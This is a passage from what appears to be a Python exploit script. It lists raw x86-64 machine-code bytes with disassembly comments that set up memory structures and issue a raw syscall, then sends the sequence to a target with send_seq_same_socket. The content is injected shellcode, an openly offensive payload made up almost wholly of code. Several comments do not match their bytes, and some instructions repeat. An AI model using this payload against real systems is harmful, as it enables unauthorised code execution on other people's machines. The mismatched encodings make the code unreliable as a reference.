    b'\x48\xc7\x83\x08\x03\x00\x00\x00\x00\x00\x00',     # 0x6c5: mov    QWORD PTR [rbx+0x308],0x0
    b'\x48\xc7\x83\x10\x03\x00\x00\x00\x00\x00\x00',     # 0x6d0: mov    QWORD PTR [rbx+0x310],0x0
    b'\x48\xc7\x83\x18\x03\x00\x00\x00\x00\x00\x00',     # 0x6db: mov    QWORD PTR [rbx+0x318],0x0
    b'\x48\xc7\x83\x20\x03\x00\x00\x00\x00\x00\x00',     # 0x6e6: mov    QWORD PTR [rbx+0x320],0x0
    b'\x48\xc7\x83\x28\x03\x00\x00\x00\x00\x00\x00',     # 0x6f1: mov    QWORD PTR [rbx+0x328],0x0
    b'\x48\xc7\x83\x30\x03\x00\x00\x00\x00\x00\x00',     # 0x6fc: mov    QWORD PTR [rbx+0x330],0x0
    b'\x48\xc7\x83\x38\x03\x00\x00\x00\x00\x00\x00',     # 0x707: mov    QWORD PTR [rbx+0x338],0x0
    b'\x48\xc7\x83\x40\x03\x00\x00\x00\x00\x00\x00',     # 0x712: mov    QWORD PTR [rbx+0x340],0x0
    b'\x48\xc7\x83\x48\x03\x00\x00\x00\x00\x00\x00',     # 0x71d: mov    QWORD PTR [rbx+0x348],0x0
    b'\x48\xc7\x83\x50\x03\x00\x00\x00\x00\x00\x00',     # 0x728: mov    QWORD PTR [rbx+0x350],0x0
    b'\x48\xc7\x83\x58\x03\x00\x00\x00\x00\x00\x00',     # 0x733: mov    QWORD PTR [rbx+0x358],0x0
    b'\x48\xc7\x83\x60\x03\x00\x00\x00\x00\x00\x00',     # 0x73e: mov    QWORD PTR [rbx+0x360],0x0
    b'\x48\xc7\x83\x68\x03\x00\x00\x00\x00\x00\x00',     # 0x749: mov    QWORD PTR [rbx+0x368],0x0
    b'\x48\xc7\x83\x70\x03\x00\x00\x00\x00\x00\x00',     # 0x754: mov    QWORD PTR [rbx+0x370],0x0
    b'\x48\xc7\x83\x78\x03\x00\x00\x00\x00\x00\x00',     # 0x75f: mov    QWORD PTR [rbx+0x378],0x0
    b'\x48\xc7\x83\x80\x03\x00\x00\x00\x00\x00\x00',     # 0x76a: mov    QWORD PTR [rbx+0x380],0x0
    b'\x48\xc7\x83\x88\x03\x00\x00\x00\x00\x00\x00',     # 0x775: mov    QWORD PTR [rbx+0x388],0x0
    b'\x48\xc7\x83\x90\x03\x00\x00\x00\x00\x00\x00',     # 0x780: mov    QWORD PTR [rbx+0x390],0x0
    b'\x48\xc7\x83\x98\x03\x00\x00\x00\x00\x00\x00',     # 0x78b: mov    QWORD PTR [rbx+0x398],0x0
    b'\x48\xc7\x83\xa0\x03\x00\x00\x00\x00\x00\x00',     # 0x796: mov    QWORD PTR [rbx+0x3a0],0x0
    b'\x48\xc7\x83\xa8\x03\x00\x00\x00\x00\x00\x00',     # 0x7a1: mov    QWORD PTR [rbx+0x3a8],0x0
    b'\x48\xc7\x83\xb0\x03\x00\x00\x00\x00\x00\x00',     # 0x7ac: mov    QWORD PTR [rbx+0x3b0],0x0
    b'\x48\xc7\x83\xb8\x03\x00\x00\x00\x00\x00\x00',     # 0x7b7: mov    QWORD PTR [rbx+0x3b8],0x0
    b'\x48\xc7\x83\xc0\x03\x00\x00\x00\x00\x00\x00',     # 0x7c2: mov    QWORD PTR [rbx+0x3c0],0x0
    b'\x48\xc7\x83\xc8\x03\x00\x00\x00\x00\x00\x00',     # 0x7cd: mov    QWORD PTR [rbx+0x3c8],0x0
    b'\x48\xc7\x83\xd0\x03\x00\x00\x00\x00\x00\x00',     # 0x7d8: mov    QWORD PTR [rbx+0x3d0],0x0
    b'\x48\xc7\x83\xd8\x03\x00\x00\x00\x00\x00\x00',     # 0x7e3: mov    QWORD PTR [rbx+0x3d8],0x0
    b'\x48\xc7\x83\xe0\x03\x00\x00\x00\x00\x00\x00',     # 0x7ee: mov    QWORD PTR [rbx+0x3e0],0x0
    b'\x48\xc7\x83\xe8\x03\x00\x00\x00\x00\x00\x00',     # 0x7f9: mov    QWORD PTR [rbx+0x3e8],0x0
    b'\x48\xc7\x83\xf0\x03\x00\x00\x58\x0c\x00\x00',             # 0x804: mov    QWORD PTR [rbx+0x3f0],0xc58 
    b'\x48\xc7\x83\xf8\x03\x00\x00\x00\x00\x00\x00',             # 0x80f: mov    QWORD PTR [rbx+0x3f8],0x0
    b'\x48\xc7\x83\x00\x04\x00\x00\x00\x00\x00\x00',     # 0x81a: mov    QWORD PTR [rbx+0x400],0x0
    b'\x48\xc7\x83\x08\x04\x00\x00\x00\x00\x00\x00',     # 0x825: mov    QWORD PTR [rbx+0x408],0x0
    b'\x4c\x8b\xbc\x24\x30\x31\x00\x00',                 # 0x830: mov    r15,QWORD PTR [rsp+0x2130]
    b'\x48\x81\xc4\x00\x20\x00\x00',                     # 0x838: add    rsp,0x1000
    b'\xc7\x84\x24\x20\x10\x00\x00\x30\x00\x00\x00',     # 0x83f: mov    DWORD PTR [rsp+0x1020],0x30
    b'\x48\xc7\x84\x24\x50\x10\x00\x00\x58\x00\x00\x00', # 0x84a: mov    QWORD PTR [rsp+0x1050],0x58
    b'\xc6\x84\x24\x2a\x04\x00\x00\x01',                 # 0x856: mov    BYTE PTR [rsp+0x42a],0x1
    b'\x48\x89\x84\x24\x38\x11\x00\x00',                 # 0x85e: mov    QWORD PTR [rsp+0x1138],rax
    b'\x48\x8d\x84\x24\x00\x01\x00\x00',                 # 0x866: lea    rax,[rsp+0x100]
    b'\x48\x89\x84\x24\x38\x11\x00\x00',                 # 0x86e: mov    QWORD PTR [rsp+0x1138],rax
    b'\x48\x8b\xd8',                                     # 0x876: mov    rbx,rax
    b'\x48\xc7\xc0\xa8\x00\x00\x00',                     # 0x879: mov    rax,0xa8
    b'\x48\x89\x03',                                     # 0x880: mov    QWORD PTR [rbx],rax
    b'\x48\xc7\x43\x08\x03\x00\x01\x00',                 # 0x883: mov    QWORD PTR [rbx+0x8],0x10003
    b'\x48\xc7\x43\x10\x10\x00\x00\x00',                 # 0x88b: mov    QWORD PTR [rbx+0x10],0x10
    b'\x48\x8d\x84\x24\xa0\x10\x00\x00',                 # 0x893: lea    rax,[rsp+0x10a0]
    b'\x48\x89\x43\x18',                                 # 0x89b: mov    QWORD PTR [rbx+0x18],rax
    b'\x48\xc7\x43\x20\x00\x00\x00\x00',                 # 0x89f: mov    QWORD PTR [rbx+0x20],0x0
    b'\x48\xc7\x43\x28\x06\x00\x00\x00',                 # 0x8a7: mov    QWORD PTR [rbx+0x28],0x6
    b'\x48\xc7\x43\x30\x40\x00\x00\x00',                 # 0x8af: mov    QWORD PTR [rbx+0x30],0x40
    b'\x48\x8d\x84\x24\xb0\x10\x00\x00',                 # 0x8b7: lea    rax,[rsp+0x10b0]
    b'\x48\x89\x43\x38',                                 # 0x8bf: mov    QWORD PTR [rbx+0x38],rax
    b'\x48\xc7\x43\x40\x00\x00\x00\x00',                 # 0x8c3: mov    QWORD PTR [rbx+0x40],0x0
    b'\x48\xc7\x43\x48\x05\x00\x02\x00',                 # 0x8cb: mov    QWORD PTR [rbx+0x48],0x20005
    b'\x48\x0f\xb7\x84\x24\xc0\x0f\x00\x00',             # 0x8d3: movzx  rax,WORD PTR [rsp+0xfc0]
    b'\x48\x89\x43\x50',                                 # 0x8dc: mov    QWORD PTR [rbx+0x50],rax
    b'\x48\x8b\x84\x24\xc8\x0f\x00\x00',                 # 0x8e0: mov    rax,QWORD PTR [rsp+0xfc8]
    b'\x48\x89\x43\x58',                                 # 0x8e8: mov    QWORD PTR [rbx+0x58],rax
    b'\x48\xc7\x43\x60\x00\x00\x00\x00',                 # 0x8ec: mov    QWORD PTR [rbx+0x60],0x0
    b'\x48\xc7\x43\x68\x0a\x00\x02\x00',                 # 0x8f4: mov    QWORD PTR [rbx+0x68],0x2000a
    b'\x48\xc7\x43\x70\x08\x00\x00\x00',                 # 0x8fc: mov    QWORD PTR [rbx+0x70],0x8
    b'\x48\x8d\x84\x24\x00\x11\x00\x00',                 # 0x904: lea    rax,[rsp+0x1100]
    b'\x48\x89\x43\x78',                                 # 0x90c: mov    QWORD PTR [rbx+0x78],rax
    b'\x48\xc7\x83\x80\x00\x00\x00\x00\x00\x00\x00',     # 0x910: mov    QWORD PTR [rbx+0x80],0x0
    b'\x48\x8d\x84\x24\x10\x11\x00\x00',                 # 0x91b: lea    rax,[rsp+0x1110]
    b'\x66\xc7\x00\x00\x10',                             # 0x923: mov    WORD PTR [rax],0x1000
    b'\x66\xc7\x40\x04\x00\x00',                         # 0x928: mov    WORD PTR [rax+0x4],0x0
    b'\x48\xc7\x83\x88\x00\x00\x00\x10\x00\x02\x00',     # 0x92e: mov    QWORD PTR [rbx+0x88],0x20010
    b'\x48\xc7\x83\x90\x00\x00\x00\x08\x00\x00\x00',     # 0x939: mov    QWORD PTR [rbx+0x90],0x8
    b'\x48\x8d\x84\x24\x10\x11\x00\x00',                 # 0x944: lea    rax,[rsp+0x1110]
    b'\x48\x89\x83\x98\x00\x00\x00',                     # 0x94c: mov    QWORD PTR [rbx+0x98],rax
    b'\x48\xc7\x83\xa0\x00\x00\x00\x00\x00\x00\x00',     # 0x953: mov    QWORD PTR [rbx+0xa0],0x0
    b'\x48\x89\x83\x98\x00\x00\x00',                     # 0x95e: mov    QWORD PTR [rbx+0x98],rax
    b'\x48\xc7\x83\xa0\x00\x00\x00\x00\x00\x00\x00',     # 0x965: mov    QWORD PTR [rbx+0xa0],0x0
    b'\x48\x8d\x8c\x24\x20\x11\x00\x00',                 # 0x970: lea    rcx,[rsp+0x1120]
    b'\x48\x8d\x94\x24\x28\x11\x00\x00',                 # 0x978: lea    rdx,[rsp+0x1128]
    b'\x41\xb8\x00\x00\x00\x02',                         # 0x980: mov    r8d,0x2000000
    b'\x41\xb9\x00\x00\x00\x02',                         # 0x986: mov    r9d,0x2000000
    b'\x48\x8d\x84\x24\x20\x10\x00\x00',                 # 0x98c: lea    rax,[rsp+0x1020]
    b'\x48\x89\x44\x24\x20',                             # 0x994: mov    QWORD PTR [rsp+0x20],rax
    b'\x48\x8d\x84\x24\x20\x10\x00\x00',                 # 0x999: lea    rax,[rsp+0x1020]
    b'\x48\x89\x44\x24\x28',                             # 0x9a1: mov    QWORD PTR [rsp+0x28],rax
    b'\xc7\x44\x24\x30\x00\x00\x00\x00',                 # 0x9a6: mov    DWORD PTR [rsp+0x30],0x0
    b'\xc7\x44\x24\x38\x00\x00\x00\x00',                 # 0x9ae: mov    DWORD PTR [rsp+0x38],0x0
    b'\x49\x8b\xc7',                                     # 0x9b6: mov    rax,r15
    b'\x4c\x89\x7c\x24\x40',                             # 0x9b9: mov    QWORD PTR [rsp+0x40],r15
    b'\x48\x8d\x84\x24\x50\x10\x00\x00',                 # 0x9be: lea    rax,[rsp+0x1050]
    b'\x48\x89\x44\x24\x48',                             # 0x9c6: mov    QWORD PTR [rsp+0x48],rax
    b'\x48\x8b\x84\x24\x38\x11\x00\x00',                 # 0x9cb: mov    rax,QWORD PTR [rsp+0x1138]
    b'\x48\x89\x44\x24\x50',                             # 0x9d3: mov    QWORD PTR [rsp+0x50],rax
    b'\x4c\x8b\xd1',                                     # 0x9d8: mov    r10,rcx
    b'\xb8\xd1\x00\x00\x00',                             # 0x9db: mov    eax,0xd1
    b'\x41\x56',                                         # 0x9e0: push   r14
    b'\x0f\x05',                                         # 0x9e2: syscall
    b'\x41\x5e',                                         # 0x9e4: pop    r14
    b'\x00\x00',                                         # 0x9e6: add    BYTE PTR [rax],al
    b'\x00\x00',                                         # 0x9e8: add    BYTE PTR [rax],al
    b'\x00\x00',                                         # 0x9ea: add    BYTE PTR [rax],al
    b'\x00\x00',                                         # 0x9ec: add    BYTE PTR [rax],al
    b'\x00\x00',                                         # 0x9ee: add    BYTE PTR [rax],al
    b'\x00\x00',                                         # 0x9f0: add    BYTE PTR [rax],al
    b'\x00\x00',                                         # 0x9f2: add    BYTE PTR [rax],al
    b'\x00\x00',                                         # 0x9f4: add    BYTE PTR [rax],al
    b'\x00\x00',                                         # 0x9f6: add    BYTE PTR [rax],al
    b'\x00\x00',                                         # 0x9f8: add    BYTE PTR [rax],al
    b'\x00\x00',                                         # 0x9fa: add    BYTE PTR [rax],al
    b'\x00\x00',                                         # 0x9fc: add    BYTE PTR [rax],al
    b'\x00\x00',                                         # 0x9fe: add    BYTE PTR [rax],al
]


send_seq_same_socket(seq)
